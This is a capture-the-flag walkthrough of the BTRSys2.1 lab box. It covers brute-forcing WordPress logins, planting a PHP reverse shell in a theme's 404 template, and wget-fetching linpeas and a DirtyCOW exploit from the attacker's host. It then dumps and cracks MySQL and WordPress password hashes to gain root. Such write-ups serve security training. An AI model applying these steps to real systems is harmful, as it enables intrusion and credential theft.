# BTRSys2.1

## Initial access

Ran `autorecon` to enumerate open ports and services:

```
sudo autorecon 192.168.236.32
```

Open ports discovered:

- **21** — FTP (vsftpd 3.0.3)
  - Anonymous login allowed
- **22** — SSH (OpenSSH 7.2p2 Ubuntu 4ubuntu2.1, protocol 2.0)
- **80** — HTTP (Apache httpd 2.4.18, Ubuntu)
  - Additional webpages:
    - `http://192.168.142.50/robots.txt`
    - `http://192.168.142.50/1.gif`
    - `http://192.168.142.50/2.gif`
    - `http://192.168.142.50/wordpress/`
    - `http://192.168.142.50/INSTALL`
    - `http://192.168.142.50/CHANGELOG`
    - `http://192.168.142.50/COPYING`

### FTP Enumeration

Attempted to connect via FTP as anonymous:

```
ftp anonymous@192.168.142.50
Connected to 192.168.142.50.
220 (vsFTPd 3.0.3)
331 Please specify the password.
Password:
230 Login successful.

ftp> ls -al
drwxr-xr-x    2 0        118          4096 Mar 20  2017 .
drwxr-xr-x    2 0        118          4096 Mar 20  2017 ..
```

The directory was empty, so enumeration continued on the HTTP service.

### Web Service Enumeration

The root HTTP path displayed a GIF of a snake (`1.gif`), which linked to a second GIF (`2.gif`).

Checked `robots.txt`:

```
Disallow: Hackers
Allow: /wordpress/
```

The file pointed to a WordPress installation at `http://192.168.142.50/wordpress/`.

### WordPress Enumeration

Enumerated WordPress users and attempted password cracking:

```
wpscan --url http://192.168.142.50/wordpress/ -e u -P /usr/share/wordlists/rockyou.txt
...
[+] btrisk
 | Found By: Author Posts - Display Name (Passive Detection)

[+] admin
 | Found By: Author Id Brute Forcing - Author Pattern (Aggressive Detection)

[i] 2 user(s) Identified.
[+] Performing password attack on Xmlrpc Multicall against 2 user/s
[SUCCESS] - admin / admin
```

Two users were identified: `btrisk` and `admin`. The `admin` account was cracked with the password `admin`, but `btrisk`'s password could not be broken.

Logged in as `admin` at `http://192.168.142.50/wordpress/wp-login.php` using the credentials `admin:admin`.

Edited the WordPress TwentyFourteen theme's 404 Template (Appearance > Editor > 404 Template) to a PHP reverse shell.

Accessed the malicious template at `http://192.168.142.50/wordpress/wp-content/themes/twentyfourteen/404.php` and caught the reverse shell with `penelope`:

```
www-data@lab-pg-20-ubuntu16-btrsys-242-092:/$ whoami
www-data
```

Retrieved the local flag:

```
www-data@lab-pg-20-ubuntu16-btrsys-242-092:/$ find / -name local.txt 2>/dev/null
/home/btrisk/local.txt

www-data@lab-pg-20-ubuntu16-btrsys-242-092:/$ cat /home/btrisk/local.txt
b39b4e25d3b70ceddbc4ee208e0c1486
```

## Privilege escalation

Uploaded `linpeas.sh` to the target via a Python HTTP server:

```
# Host
python3 -m http.server 9001

ip a
inet 192.168.45.208/24

# Target
www-data@lab-pg-20-ubuntu16-btrsys-242-092:/$ cd /tmp
www-data@lab-pg-20-ubuntu16-btrsys-242-092:/tmp$ which wget
/usr/bin/wget

www-data@lab-pg-20-ubuntu16-btrsys-242-092:/tmp$ wget http://192.168.45.208:9001/linux/enum/linpeas.sh
```

Ran `linpeas.sh` for privilege escalation enumeration:

```
www-data@lab-pg-20-ubuntu16-btrsys-242-092:/tmp$ chmod +x linpeas.sh
www-data@lab-pg-20-ubuntu16-btrsys-242-092:/tmp$ ./linpeas.sh
```

LinPEAS identified two key findings:

1. **DirtyCow (CVE-2016-5195)** — The kernel matched the DirtyCow exploit criteria (`pkg=linux-kernel,ver>=2.6.22,ver<=4.8.3`).
2. **WordPress configuration file** — `/var/www/html/wordpress/wp-config.php` contained MySQL credentials:

```
-rw-rw-r-- 1 btrisk lxd 3486 Aug 18 12:20 /var/www/html/wordpress/wp-config.php
define('DB_NAME', 'wordpress');
define('DB_USER', 'root');
define('DB_PASSWORD', 'rootpassword!');
define('DB_HOST', 'localhost');
```

The file `/home/btrisk/.sudo_as_admin_successful` was also found but was empty.

Attempted the DirtyCow kernel exploit as a privilege escalation vector:

```
www-data@lab-pg-20-ubuntu16-btrsys-242-092:/tmp$ wget http://192.168.45.208:9001/linux/exploits/dirtyCOW/DirtyCOW_64

www-data@lab-pg-20-ubuntu16-btrsys-242-092:/tmp$ chmod +x DirtyCOW_64
www-data@lab-pg-20-ubuntu16-btrsys-242-092:/tmp$ ./DirtyCOW_64
/etc/passwd successfully backed up to /tmp/passwd.bak
Please enter the new password: root

www-data@lab-pg-20-ubuntu16-btrsys-242-092:/tmp$ su
Password: root
su: Authentication failure
```

The exploit appeared to succeed but `su` failed with an authentication error. The target kernel was likely patched beyond the vulnerable range (Ubuntu 16.04 LTS requires kernel < 4.4.0-45 for DirtyCow to work).

Connected to MySQL using the credentials found in `wp-config.php`:

```
www-data@lab-pg-20-ubuntu16-btrsys-242-092:/tmp$ mysql -u root -p'rootpassword!'
```

Enumerated the databases and tables:

```
mysql> show databases;
+--------------------+
| Database           |
+--------------------+
| information_schema |
| deneme             |
| mysql              |
| performance_schema |
| phpmyadmin         |
| sys                |
| wordpress          |
+--------------------+

mysql> select User, authentication_string from mysql.user;
+------------------+-------------------------------------------+
| User             | authentication_string                     |
+------------------+-------------------------------------------+
| root             | *CBE70E8EFEC686415DAA1FDAD3366E4E3CBFB054 |
| mysql.sys        | *THISISNOTAVALIDPASSWORDTHATCANBEUSEDHERE |
| debian-sys-maint | *2F25DBB5350A24EC4A033EC3B8AECEC3DFCD1F08 |
| phpmyadmin       | *00A51F3F48415C7D4E8908980D443C29C69B60C9 |
| btrisk           | *C6BC7C8E7FC79FCBC09C05E65F6BBDA781FCD6D0 |
+------------------+-------------------------------------------+

mysql> select user_login, user_pass from wordpress.wp_users;
+------------+----------------------------------+
| user_login | user_pass                        |
+------------+----------------------------------+
| root       | a318e4507e5a74604aafb45e4741edd3 |
| admin      | 21232f297a57a5a743894a0e4a801fc3 |
+------------+----------------------------------+
```

Two sets of password hashes were extracted — one from the `mysql.user` table and another from `wordpress.wp_users`.

Cracked the `mysql.user` hashes using Hashcat (mode 300 = MySQL4.1/MySQL5):

```
hashcat -m 300 hash.txt /usr/share/wordlists/rockyou.txt
...
00a51f3f48415c7d4e8908980d443C29c69b60c9:12345
```

The `phpmyadmin` user's hash cracked to `12345`, but the remaining hashes could not be cracked locally.

Cracked the `wordpress.wp_users` MD5 hashes using Hashcat (mode 0 = MD5):

```
hashcat -m 0 hash.txt /usr/share/wordlists/rockyou.txt
...
21232f297a57a5a743894a0e4a801fc3:admin
```

The `admin` user's hash cracked to `admin`, but the `root` user's hash (`a318e4507e5a74604aafb45e4741edd3`) could not be cracked locally.

Used the online service [hashes.com](https://hashes.com/en/decrypt/hash) to crack the remaining hashes:

```
Found:
00a51f3f48415c7d4e8908980d443C29C69B60C9:12345
21232f297a57a5a743894a0e4a801fc3:admin
a318e4507e5a74604aafb45e4741edd3:roottoor
c6bc7c8e7fc79fcbc09c05e65f6bbda781fcd6d0:Gh0stTrac3
cbe70e8efec686415daa1fdad3366e4e3cbfb054:rootpassword!
```

Attempted to switch to `root` or `btrisk` using the cracked passwords. The credentials `root:roottoor` provided a root shell:

```
root@lab-pg-20-ubuntu16-btrsys-242-092:/tmp# whoami
root
```

Retrieved the proof flag:

```
root@lab-pg-20-ubuntu16-btrsys-242-092:/tmp# cd /root
root@lab-pg-20-ubuntu16-btrsys-242-092:~# cat proof.txt
55f264d5cbcf1ee47c8f2e85a1396a10
```
